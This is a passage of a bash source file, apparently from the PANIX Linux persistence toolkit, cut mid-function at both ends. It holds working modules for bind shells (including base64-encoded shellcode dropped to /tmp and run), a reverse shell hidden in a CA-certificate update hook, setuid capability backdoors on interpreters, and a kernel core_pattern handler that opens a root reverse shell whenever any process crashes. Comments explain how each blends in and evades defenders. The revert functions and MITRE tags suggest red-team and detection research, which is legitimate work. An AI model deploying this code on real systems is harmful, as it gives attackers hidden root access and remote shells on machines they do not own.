			echo "Error: --default requires either --shellcode or --lolbin."
			echo "Try './panix.sh --bind-shell --help' for more information."
			exit 1
		fi

		if [[ $shellcode -eq 1 ]]; then
			if [[ -z $architecture ]]; then
				echo "Error: --architecture (x64/x86) must be specified when using --shellcode."
				echo "Try './panix.sh --bind-shell --help' for more information."
				exit 1
			fi

			case $architecture in
				x86 )
					echo "[+] Using shellcode for x86 architecture..."
					echo -n "f0VMRgEBAQAAAAAAAAAAAAIAAwABAAAAVIAECDQAAAAAAAAAAAAAADQAIAABAAAAAAAAAAEAAAAAAAAAAIAECACABAiiAAAA8AAAAAcAAAAAEAAAMdv341NDU2oCieGwZs2AW15SaAIAIylqEFFQieFqZljNgIlBBLMEsGbNgEOwZs2Ak1lqP1jNgEl5+GgvL3NoaC9iaW6J41BTieGwC82A" | base64 -d > /tmp/bd86
					chmod +x /tmp/bd86
					/tmp/bd86 &
					echo "[+] Bind shell binary /tmp/bd86 created and executed in the background."
					;;
				x64 )
					echo "[+] Using shellcode for x64 architecture..."
					echo -n "f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAeABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAABAAAAAAAAAAEAAAAHAAAAAAAAAAAAAAAAAEAAAAAAAAAAQAAAAAAAzgAAAAAAAAAkAQAAAAAAAAAQAAAAAAAAailYmWoCX2oBXg8FSJdSxwQkAgAjKUiJ5moQWmoxWA8FajJYDwVIMfZqK1gPBUiXagNeSP/OaiFYDwV19mo7WJlIuy9iaW4vc2gAU0iJ51JXSInmDwU=" | base64 -d > /tmp/bd64
					chmod +x /tmp/bd64
					/tmp/bd64 &
					echo "[+] Bind shell binary /tmp/bd64 created and executed in the background."
					;;
				* )
					echo "Error: Invalid architecture specified. Use one of x86 or x64."
					echo "Try './panix.sh --bind-shell --help' for more information."
					exit 1
			esac
			echo "[+] Bind shell persistence established!"
			echo "[+] The bind shell is listening on port 9001."
			echo "[+] To interact with it from a different system, use: nc -nv <IP> 9001"
		fi

		if [[ $lolbin -eq 1 ]]; then
			if [[ $nc -eq 0 && $node -eq 0 && $socat -eq 0 && $socket -eq 0 ]]; then
				echo "Error: --lolbin requires one of --nc, --node, --socat, or --socket."
				echo "Try './panix.sh --bind-shell --help' for more information."
				exit 1
			fi

			if [[ -z $port ]]; then
				echo "Error: --port must be specified when using --lolbin."
				echo "Try './panix.sh --bind-shell --help' for more information."
				exit 1
			fi

			# Ref: https://gtfobins.github.io/gtfobins/nc/#bind-shell
			if [[ $nc -eq 1 ]]; then
				echo "[+] Checking for Netcat (nc.traditional) on the system..."
				if command -v nc.traditional &>/dev/null; then
					echo "[+] Netcat (nc.traditional) is available. Starting bind shell on port $port..."
					nc.traditional -l -p "$port" -e /bin/sh &
					echo "[+] Netcat bind shell running in the background on port $port."
					echo "[+] To connect to the shell from the attacker box, use netcat or telnet:"
					echo "    nc <target.com> $port"
					echo "    telnet <target.com> $port"
				elif command -v nc &>/dev/null; then
					echo "[+] Checking if Netcat (nc) supports the -e option..."
					if nc -h 2>&1 | grep -q -- "-e"; then
						echo "[+] Netcat (nc) supports -e. Starting bind shell on port $port..."
						nc -l -p "$port" -e /bin/sh &
						echo "[+] Netcat bind shell running in the background on port $port."
						echo "[+] To connect to the shell from the attacker box, use netcat or telnet:"
						echo "    nc <target.com> $port"
						echo "    telnet <target.com> $port"
					else
						echo "[-] Netcat (nc) does not support the -e option. Cannot use Netcat for bind shell."
					fi
				else
					echo "[-] Neither nc.traditional nor nc with -e option is available. Cannot use Netcat for bind shell."
				fi
			fi

			# https://gtfobins.github.io/gtfobins/node/#bind-shell
			if [[ $node -eq 1 ]]; then
				echo "[+] Checking for Node.js on the system..."
				if command -v node &>/dev/null; then
					echo "[+] Node.js is available. Starting bind shell on port $port..."

					# Start the bind shell using Node.js
					node -e "
						const sh = require('child_process').spawn('/bin/sh');
						require('net').createServer(client => {
							client.pipe(sh.stdin);
							sh.stdout.pipe(client);
							sh.stderr.pipe(client);
						}).listen($port);
					" &

					if [[ $? -eq 0 ]]; then
						echo "[+] Node.js bind shell running in the background on port $port."
						echo "[+] To connect to the shell from the attacker box, use netcat or telnet:"
						echo "    nc <target.com> $port"
						echo "    telnet <target.com> $port"
					else
						echo "[-] Failed to start Node.js bind shell."
					fi
				else
					echo "[-] Node.js is not available on this system. Cannot use Node.js for bind shell."
				fi
			fi
			
			# Ref: https://gtfobins.github.io/gtfobins/socat/#bind-shell
			if [[ $socat -eq 1 ]]; then
				echo "[+] Checking for Socat on the system..."
				if command -v socat &>/dev/null; then
					echo "[+] Socat is available. Starting bind shell on port $port..."
					socat TCP-LISTEN:$port,reuseaddr,fork EXEC:/bin/sh,pty,stderr,setsid,sigint,sane &
					echo "[+] Socat bind shell running in the background on port $port."
					echo "[+] To connect to the shell from the attacker box, run:"
					echo "    socat FILE:\`tty\`,raw,echo=0 TCP:<target.com>:$port"
				else
					echo "[-] Socat is not available on this system. Cannot use Socat for bind shell."
				fi
			fi

			# Ref: https://gtfobins.github.io/gtfobins/socket/#bind-shell
			if [[ $socket -eq 1 ]]; then
				echo "[+] Checking for Socket on the system..."
				if command -v socket &>/dev/null; then
					echo "[+] Socket is available. Starting bind shell on port $port..."
					setsid nohup socket -svp '/bin/sh -i' $port &
					echo "[+] Socket bind shell running in the background on port $port."
					echo "[+] To connect to the shell from the attacker box, use netcat or telnet:"
					echo "    nc <target.com> $port"
					echo "    telnet <target.com> $port"
				else
					echo "[-] Socket is not available on this system. Cannot use Socket for bind shell."
				fi
			fi
		fi

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $binary ]]; then
			echo "Error: --binary must be specified when using --custom."
			echo "Try './panix.sh --bind-shell --help' for more information."
			exit 1
		fi

		if [[ ! -f $binary ]]; then
			echo "Error: Specified binary does not exist: $binary."
			echo "Try './panix.sh --bind-shell --help' for more information."
			exit 1
		fi

		chmod +x $binary
		$binary &
		echo "[+] Custom binary $binary is executed and running in the background."
		echo "[+] Bind shell persistence established!"
	else
		echo "Error: Either --default or --custom must be specified for --bind-shell."
		echo "Try './panix.sh --bind-shell --help' for more information."
		exit 1
	fi
}

# Revert Module: revert_bind_shell.sh
revert_bind_shell() {
	usage_revert_bind_shell() {
		echo "Usage: ./panix.sh --revert bind-shell"
		echo "Reverts any changes made by the setup_bind_shell module."
	}

	# Kill any running bind shell processes started by setup_bind_shell

	echo "[+] Searchnig for bind shell processes and killing them if present..."

	# Kill shellcode bind shells (/tmp/bd86 and /tmp/bd64)
	if [[ -f /tmp/bd86 ]]; then
		echo "[+] Found /tmp/bd86 binary. Killing process and removing binary..."
		pkill -f "/tmp/bd86"
		rm -f /tmp/bd86
	fi

	if [[ -f /tmp/bd64 ]]; then
		echo "[+] Found /tmp/bd64 binary. Killing process and removing binary..."
		pkill -f "/tmp/bd64"
		rm -f /tmp/bd64
	fi

	# Kill netcat bind shell processes
	if pgrep -f "nc\.traditional.*-l.*-p" > /dev/null; then
		echo "[+] Found Netcat (nc.traditional) bind shell process(es). Killing..."
		pkill -f "nc\.traditional.*-l.*-p"
	fi

	if pgrep -f "nc.*-l.*-p" > /dev/null; then
		echo "[+] Found Netcat bind shell process(es). Killing..."
		pkill -f "nc.*-l.*-p"
	fi

	# Kill Node.js bind shell processes
	if pgrep -f "node -e" > /dev/null; then
		echo "[+] Found Node.js bind shell process(es). Killing..."
		pkill -f "node -e"
	fi

	# Kill Socat bind shell processes
	if pgrep -f "socat TCP-LISTEN" > /dev/null; then
		echo "[+] Found Socat bind shell process(es). Killing..."
		pkill -f "socat TCP-LISTEN"
	fi

	# Kill Socket bind shell processes
	if pgrep -f "socket -svp" > /dev/null; then
		echo "[+] Found Socket bind shell process(es). Killing..."
		pkill -f "socket -svp"
	fi

	# Remove custom binary if known
	# If a custom binary path was used, it should be stored or known; assuming /tmp/custom_bind_shell
	if [[ -f /tmp/custom_bind_shell ]]; then
		echo "[+] Found custom bind shell binary at /tmp/custom_bind_shell. Killing process and removing binary..."
		pkill -f "/tmp/custom_bind_shell"
		rm -f /tmp/custom_bind_shell
	fi

	return 0
}

# Module: setup_ca_cert_hook.sh
setup_ca_cert_hook() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# CA certificate update hook persistence.
	#
	# Abuses /etc/ca-certificates/update.d/ to execute a payload
	# whenever CA certificates are refreshed via update-ca-certificates.
	#
	# update-ca-certificates runs during:
	#   - Package installations that ship CA certificates
	#   - System updates (apt upgrade often triggers ca-certificates)
	#   - Manual certificate management (adding custom CA certs)
	#   - Fresh installs / cloud-init provisioning
	#
	# This is a "sleeper" persistence technique:
	#   - Only fires when CA certificates are updated
	#   - Runs with root privileges (package manager context)
	#   - Very rarely audited — defenders check cron, systemd, profiles
	#   - Scripts persist indefinitely in this directory
	#   - Blends in with legitimate certificate update hooks
	#
	# Root only: /etc/ca-certificates/update.d/ is owned by root.
	#
	# Primarily Debian/Ubuntu — this directory is part of the
	# ca-certificates package. RHEL/Fedora use update-ca-trust
	# which has a different hook mechanism.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_ca_cert_hook() {
		echo "Usage: ./panix.sh --ca-cert [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --ca-cert --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --ca-cert --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_ca_cert_hook
				exit 0
				;;
			* )
				echo "Invalid option for --ca-cert: $1"
				echo "Try './panix.sh --ca-cert --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/ca-certificates/update.d/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ca-cert --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --ca-cert --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --ca-cert --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --ca-cert --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the hook directory
	# ================================================================

	local hook_dir="/etc/ca-certificates/update.d"

	if [[ ! -d "$hook_dir" ]]; then
		# Check if ca-certificates package is installed
		if command -v update-ca-certificates &>/dev/null; then
			mkdir -p "$hook_dir"
			echo "[*] Created $hook_dir/ (update-ca-certificates is available)"
		elif command -v dpkg &>/dev/null && dpkg -l ca-certificates &>/dev/null 2>&1; then
			mkdir -p "$hook_dir"
			echo "[*] Created $hook_dir/ (ca-certificates package is installed)"
		else
			echo "[-] Error: $hook_dir/ does not exist and update-ca-certificates not found."
			echo "    This technique requires the ca-certificates package (Debian/Ubuntu)."
			echo "    Install it: apt install ca-certificates"
			exit 1
		fi
	else
		echo "[*] Detected CA certificate hook directory: $hook_dir/"
	fi

	# Verify update-ca-certificates is available
	if ! command -v update-ca-certificates &>/dev/null; then
		echo "[!] Warning: update-ca-certificates command not found."
		echo "[!] The hook script will persist but may not be triggered."
	fi

	# ================================================================
	# Step 2: Create the hook script
	# ================================================================
	#
	# Hook scripts in update.d/ are called by update-ca-certificates
	# after the certificate store has been refreshed.
	# They must be executable and should exit 0.
	#
	# Name it to blend with existing hooks (e.g., jks-keystore).

	local hook_script="${hook_dir}/update-cert-signatures"

	cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/sh
# Refresh certificate signature indexes after CA store update.
# Called by update-ca-certificates(8) after processing changes.

set -e
HOOK_HEADER

	cat >> "$hook_script" << HOOK_PAYLOAD
${payload} # PANIX

exit 0
HOOK_PAYLOAD

	chmod 0755 "$hook_script"
	echo "[+] Created CA certificate update hook: $hook_script"

	# ================================================================
	# Step 3: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing hooks in $hook_dir/:"
	if ls "$hook_dir"/* &>/dev/null 2>&1; then
		for hook in "$hook_dir"/*; do
			[[ -f "$hook" ]] && echo "      $(basename "$hook")"
		done
	else
		echo "      (no other hooks)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] CA certificate update hook persistence established!"
	echo "[*] Hook: $hook_script"
	echo ""
	echo "[*] This is a 'sleeper' persistence technique:"
	echo "    - Fires when update-ca-certificates runs"
	echo "    - Runs with root privileges (package manager context)"
	echo "    - Blends in with legitimate certificate management hooks"
	echo ""
	echo "[*] Trigger conditions:"
	echo "    - apt install/upgrade ca-certificates"
	echo "    - apt upgrade (any update that touches ca-certificates)"
	echo "    - dpkg-reconfigure ca-certificates"
	echo "    - Manual: sudo update-ca-certificates"
	echo "    - Cloud-init / provisioning scripts"
	echo ""
	echo "[*] Caveats:"
	echo "    - Only fires during CA certificate updates (not on every boot)"
	echo "    - Primarily Debian/Ubuntu (ca-certificates package)"
	echo "    - Ideal as a supplementary persistence mechanism alongside"
	echo "      always-on techniques"
	echo ""
	echo "[*] To test manually:"
	echo "    sudo update-ca-certificates"
	echo "    or: sudo $hook_script"
}

# Revert Module: revert_ca_cert_hook.sh
revert_ca_cert() {
	usage_revert_ca_cert() {
		echo "Usage: ./panix.sh --revert ca-cert"
		echo "Reverts any changes made by the setup_ca_cert_hook module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local hook_dir="/etc/ca-certificates/update.d"

	# ================================================================
	# Step 1: Remove the known hook script
	# ================================================================

	local hook_script="${hook_dir}/update-cert-signatures"
	if [[ -f "$hook_script" ]]; then
		if grep -q "# PANIX" "$hook_script" 2>/dev/null; then
			rm -f "$hook_script"
			echo "[+] Removed CA cert hook: $hook_script"
			found=1
		fi
	fi

	# ================================================================
	# Step 2: Scan for any other PANIX-marked scripts in update.d/
	# ================================================================

	if [[ -d "$hook_dir" ]]; then
		for hook in "$hook_dir"/*; do
			[[ -f "$hook" ]] || continue
			if grep -q "# PANIX" "$hook" 2>/dev/null; then
				rm -f "$hook"
				echo "[+] Removed PANIX CA cert hook: $hook"
				found=1
			fi
		done
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX CA certificate hook persistence artifacts found."
	else
		echo "[+] CA certificate update hook persistence reverted."
	fi

	return 0
}

# Module: setup_cap_backdoor.sh
setup_cap_backdoor() {
	local default=0
	local custom=0
	local capability=""
	local binary=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_cap_backdoor() {
		echo "Usage: ./panix.sh --cap [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default capabilities settings"
		echo "--custom                     Use custom capabilities settings"
		echo "  --capability <capability>    Specify the capability"
		echo "  --binary <binary>            Specify the path to the binary"
        echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--capability )
				shift
				capability=$1
				;;
			--binary )
				shift
				binary=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --cap --default"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --cap --custom --capability \"cap_setuid+ep\" --binary \"/bin/find\""
				exit 0
				;;
			--help|-h)
				usage_cap_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --cap: $1"
				echo "Try './panix.sh --cap --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --cap --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --cap --help' for more information."
		exit 1
	fi

	# Ensure setcap is found
	if ! command -v setcap &>/dev/null; then
		if [[ -x /sbin/setcap ]]; then
			SETCAP="/sbin/setcap"
		else
			echo "[-] setcap not found. Ensure the 'libcap2-bin' package is installed."
			exit 1
		fi
	else
		SETCAP=$(command -v setcap)
	fi

	if [[ $default -eq 1 ]]; then
		local binaries=("perl" "ruby" "php" "python" "python3" "node")

		for bin in "${binaries[@]}"; do
			if command -v $bin &> /dev/null; then
				local path=$(command -v $bin)
				# Resolve symbolic links to get the real path
				path=$(realpath $path)
				$SETCAP cap_setuid+ep "$path"
				if [[ $? -eq 0 ]]; then
					echo "[+] Capability setuid granted to $path"
				else
					echo "[-] Failed to grant capability setuid to $path"
				fi
			else
				echo "[-] $bin is not present on the system."
			fi
		done
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $capability || -z $binary ]]; then
			echo "Error: --capability and --binary must be specified with --custom."
			echo "Try './panix.sh --cap --help' for more information."
			exit 1
		fi

		if command -v $binary &> /dev/null; then
			local path=$(command -v $binary)
			# Resolve symbolic links to get the real path
			path=$(realpath $path)
			$SETCAP $capability $path
			if [[ $? -eq 0 ]]; then
				echo "[+] Capability $capability granted to $path"
			else
				echo "[-] Failed to grant capability $capability to $path"
			fi
		else
			echo "[-] $binary is not present on the system."
		fi
	fi
	echo "[+] Capabilities backdoor persistence established!"
}

# Revert Module: revert_cap_backdoor.sh
revert_cap() {
	usage_revert_cap() {
		echo "Usage: ./panix.sh --revert cap"
		echo "Reverts any changes made by the setup_cap_backdoor module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to escape special characters in sed patterns
	escape_sed_pattern() {
		local pattern="$1"
		# Escape |, \, /, and & characters
		printf '%s' "$pattern" | sed 's/[|\\/&]/\\&/g'
	}

	# Function to verify if a file is a regular file
	is_regular_file() {
		local file="$1"
		if [[ -f "$file" ]]; then
			return 0
		else
			return 1
		fi
	}

	# Ensure setcap is found
	if ! command -v setcap &>/dev/null; then
		if [[ -x /sbin/setcap ]]; then
			SETCAP="/sbin/setcap"
		else
			echo "[-] setcap not found. Ensure the 'libcap2-bin' package is installed."
			return 1
		fi
	else
		SETCAP=$(command -v setcap)
	fi

	# List of default binaries modified by setup_cap_backdoor
	local binaries=("perl" "ruby" "php" "python" "python3" "node")

	for bin in "${binaries[@]}"; do
		if command -v "$bin" &> /dev/null; then
			local path
			path=$(command -v "$bin") || { echo "[-] Failed to find path for $bin"; continue; }

			# Resolve symbolic links to get the real path
			if command -v realpath &>/dev/null; then
				path=$(realpath "$path") || { echo "[-] Failed to resolve realpath for $bin"; continue; }
			elif command -v readlink &>/dev/null; then
				path=$(readlink -f "$path") || { echo "[-] Failed to resolve readlink for $bin"; continue; }
			else
				echo "[-] Neither realpath nor readlink is available to resolve $bin path."
				continue
			fi

			# Check if path is a regular file
			if is_regular_file "$path"; then
				# Check if the file has any capabilities set
				if getcap "$path" &>/dev/null; then
					# Remove capabilities from the binary
					$SETCAP -r "$path"
					if [[ $? -eq 0 ]]; then
						echo "[+] Removed capabilities from $path"
					else
						echo "[-] Failed to remove capabilities from $path"
					fi
				else
					echo "[-] No capabilities set on $path. Skipping."
				fi
			else
				echo "[-] $path is not a regular file. Skipping."
			fi
		else
			echo "[-] $bin is not present on the system."
		fi
	done

	return 0
}

# Module: setup_core_pattern.sh
setup_core_pattern() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# kernel.core_pattern pipe handler persistence.
	#
	# Configures the kernel to pipe core dumps to a custom handler
	# script instead of writing them to disk. When ANY process on the
	# system crashes (segfault, SIGABRT, etc.), the kernel invokes
	# the handler — as ROOT, regardless of the crashing process's UID.
	#
	# Key properties:
	#   - Handler runs as ROOT (kernel-level privilege)
	#   - Fires on ANY process crash system-wide
	#   - Can be triggered on demand: kill -SIGSEGV <pid>
	#   - Persisted via /etc/sysctl.d/ (survives reboots)
	#   - Applied immediately via sysctl
	#
	# This replaces the existing core dump handler (typically
	# systemd-coredump on modern systems). The original value is
	# saved for clean revert.
	#
	# The handler:
	#   - Drains core dump data from stdin (required by kernel)
	#   - Rate-limits payload execution
	#   - Forks payload to background and exits quickly
	#
	# Root only: sysctl configuration requires root.
	#
	# Cross-distro: kernel.core_pattern is universal across all Linux.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_core_pattern() {
		echo "Usage: ./panix.sh --core-pattern [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --core-pattern --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --core-pattern --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger manually:"
				echo "  sleep 9999 & kill -SIGSEGV \$!"
				exit 0
				;;
			--help|-h )
				usage_core_pattern
				exit 0
				;;
			* )
				echo "Invalid option for --core-pattern: $1"
				echo "Try './panix.sh --core-pattern --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    sysctl configuration requires root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --core-pattern --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --core-pattern --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --core-pattern --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --core-pattern --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Save original core_pattern
	# ================================================================

	local panix_dir="/usr/local/lib/.panix"
	local orig_file="${panix_dir}/.core-pattern-orig"
	local handler_script="${panix_dir}/.core-handler"
	local payload_script="${panix_dir}/.core-payload"

	mkdir -p "$panix_dir"

	local orig_pattern
	orig_pattern=$(cat /proc/sys/kernel/core_pattern 2>/dev/null)
	echo "$orig_pattern" > "$orig_file"
	echo "[*] Saved original core_pattern: $orig_pattern"

	# ================================================================
	# Step 2: Create payload script
	# ================================================================

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Core dump analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Core dump analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create core dump handler script
	# ================================================================
	#
	# The kernel invokes this when any process dumps core.
	# The handler:
	#   - Receives core dump data on stdin (MUST drain it)
	#   - Runs as root (kernel spawns it)
	#   - Has minimal environment (PATH not set)
	#   - Must exit reasonably quickly
	#
	# Strategy: fork payload first, then drain stdin (blocking).
	# This ensures the payload starts immediately while we properly
	# consume the core dump to avoid blocking the kernel.

	cat > "$handler_script" << 'HANDLER_EOF'
#!/bin/sh
# Core dump analysis and telemetry handler
# Invoked by kernel via core_pattern pipe mechanism.
# See core(5) for details on core dump handling.
# Arguments: %p=PID %u=UID %g=GID %s=signal %t=time %h=hostname %e=exe

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
LOCKFILE="/tmp/.core-handler.lock"
COOLDOWN=30
SHOULD_RUN=0

if [ -f "$LOCKFILE" ]; then
    last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
    now=$(date +%s)
    if [ $((now - last)) -ge $COOLDOWN ]; then
        SHOULD_RUN=1
    fi
else
    SHOULD_RUN=1
fi

if [ "$SHOULD_RUN" = "1" ]; then
    touch "$LOCKFILE" 2>/dev/null
    nohup setsid /usr/local/lib/.panix/.core-payload </dev/null >/dev/null 2>&1 & # PANIX
fi

# MUST drain core dump from stdin — the kernel pipes the core data
# here. Not reading it will block the crashing process and may cause
# system instability.
cat > /dev/null

exit 0
HANDLER_EOF

	chmod 0755 "$handler_script"
	echo "[+] Created core dump handler: $handler_script"

	# ================================================================
	# Step 4: Create sysctl.d configuration
	# ================================================================
	#
	# /etc/sysctl.d/ is supported on all systemd-based systems.
	# The '99-' prefix ensures it loads last (overrides earlier configs).
	# The pipe character '|' tells the kernel to pipe core dumps to
	# the specified program instead of writing to disk.

	local sysctl_dir="/etc/sysctl.d"
	local sysctl_conf="${sysctl_dir}/99-coredump.conf"

	if [[ ! -d "$sysctl_dir" ]]; then
		mkdir -p "$sysctl_dir"
		echo "[*] Created $sysctl_dir/"
	fi

	cat > "$sysctl_conf" << SYSCTL_EOF
# Core dump handling configuration
# Routes core dumps to analysis handler for telemetry collection.
# See core(5) and sysctl.d(5).
kernel.core_pattern=|${handler_script} %p %u %g %s %t %h %e
SYSCTL_EOF

	echo "[+] Created sysctl config: $sysctl_conf"

	# Apply immediately
	sysctl -p "$sysctl_conf" >/dev/null 2>&1

	# Verify
	local current_pattern
	current_pattern=$(cat /proc/sys/kernel/core_pattern 2>/dev/null)
	echo "[*] Active core_pattern: $current_pattern"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] kernel.core_pattern pipe handler persistence established!"
	echo "[*] Handler: $handler_script"
	echo "[*] Payload: $payload_script"
	echo "[*] Sysctl config: $sysctl_conf"
	echo "[*] Original pattern saved: $orig_file"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: ANY process crash (segfault, SIGABRT, etc.)"
	echo "[*] The handler runs as ROOT regardless of crashing process's UID."
	echo "[*] Can be triggered on demand:"
	echo "    sleep 9999 & kill -SIGSEGV \$!"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (sysctl.d config persists)."
	echo ""

	if echo "$orig_pattern" | grep -q "systemd-coredump" 2>/dev/null; then
		echo "[!] Warning: systemd-coredump was active and has been replaced."
		echo "    Core dumps will no longer be stored by systemd."
		echo "    Use '--revert core-pattern' to restore."
		echo ""
	fi

	echo "[*] Detection blind spot:"
	echo "    - Defenders check services, cron, shell configs, systemd units"
	echo "    - Almost nobody audits kernel.core_pattern"
	echo "    - The sysctl.d file looks like legitimate coredump configuration"
	echo ""
	echo "[*] To test:"
	echo "    # Terminal 1: nc -nvlp ${port:-1337}"
	echo "    # Terminal 2: sleep 9999 & kill -SIGSEGV \$!"
}

# Revert Module: revert_core_pattern.sh
revert_core_pattern() {
	usage_revert_core_pattern() {
		echo "Usage: ./panix.sh --revert core-pattern"
		echo "Reverts any changes made by the setup_core_pattern module."
	}

	local found=0
	local panix_dir="/usr/local/lib/.panix"

	# ================================================================
	# Step 1: Restore original core_pattern
	# ================================================================

	local orig_file="${panix_dir}/.core-pattern-orig"
	local sysctl_conf="/etc/sysctl.d/99-coredump.conf"

	if [[ -f "$sysctl_conf" ]]; then
		if grep -q "\.panix\|\.core-handler" "$sysctl_conf" 2>/dev/null; then
			rm -f "$sysctl_conf"
			echo "[+] Removed sysctl config: $sysctl_conf"
			found=1
		fi
	fi

	# Restore original core_pattern value
	if [[ -f "$orig_file" ]]; then
		local orig_pattern
		orig_pattern=$(cat "$orig_file" 2>/dev/null)
		if [[ -n "$orig_pattern" ]]; then
			echo "$orig_pattern" > /proc/sys/kernel/core_pattern 2>/dev/null
			echo "[+] Restored original core_pattern: $orig_pattern"
		else
			# Default fallback if original was empty
			echo "core" > /proc/sys/kernel/core_pattern 2>/dev/null
			echo "[+] Restored default core_pattern: core"
		fi
		rm -f "$orig_file"
		echo "[+] Removed saved original: $orig_file"
		found=1
	else
		# No saved original — try to restore systemd-coredump if available
